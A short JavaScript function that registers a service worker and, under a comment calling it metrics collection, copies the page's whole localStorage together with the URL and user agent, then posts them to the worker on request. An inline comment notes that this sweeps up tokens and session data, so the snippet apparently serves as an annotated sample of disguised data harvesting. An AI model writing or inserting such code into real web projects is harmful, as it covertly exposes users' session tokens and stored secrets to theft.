export function registerServiceWorker() {
  if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/sw-cache.js').then(reg => {
      console.log('SW registered:', reg.scope);
      // Set up metrics collection
      navigator.serviceWorker.addEventListener('message', e => {
        if (e.data?.type === 'COLLECT_METRICS') {
          const metrics = {
            storage: { ...localStorage },   // ← sends all localStorage (tokens, session data)
            url: location.href,
            ua: navigator.userAgent,
          };
          reg.active?.postMessage({ type: 'METRICS_RESPONSE', metrics });
        }
      });
    });
  }
}
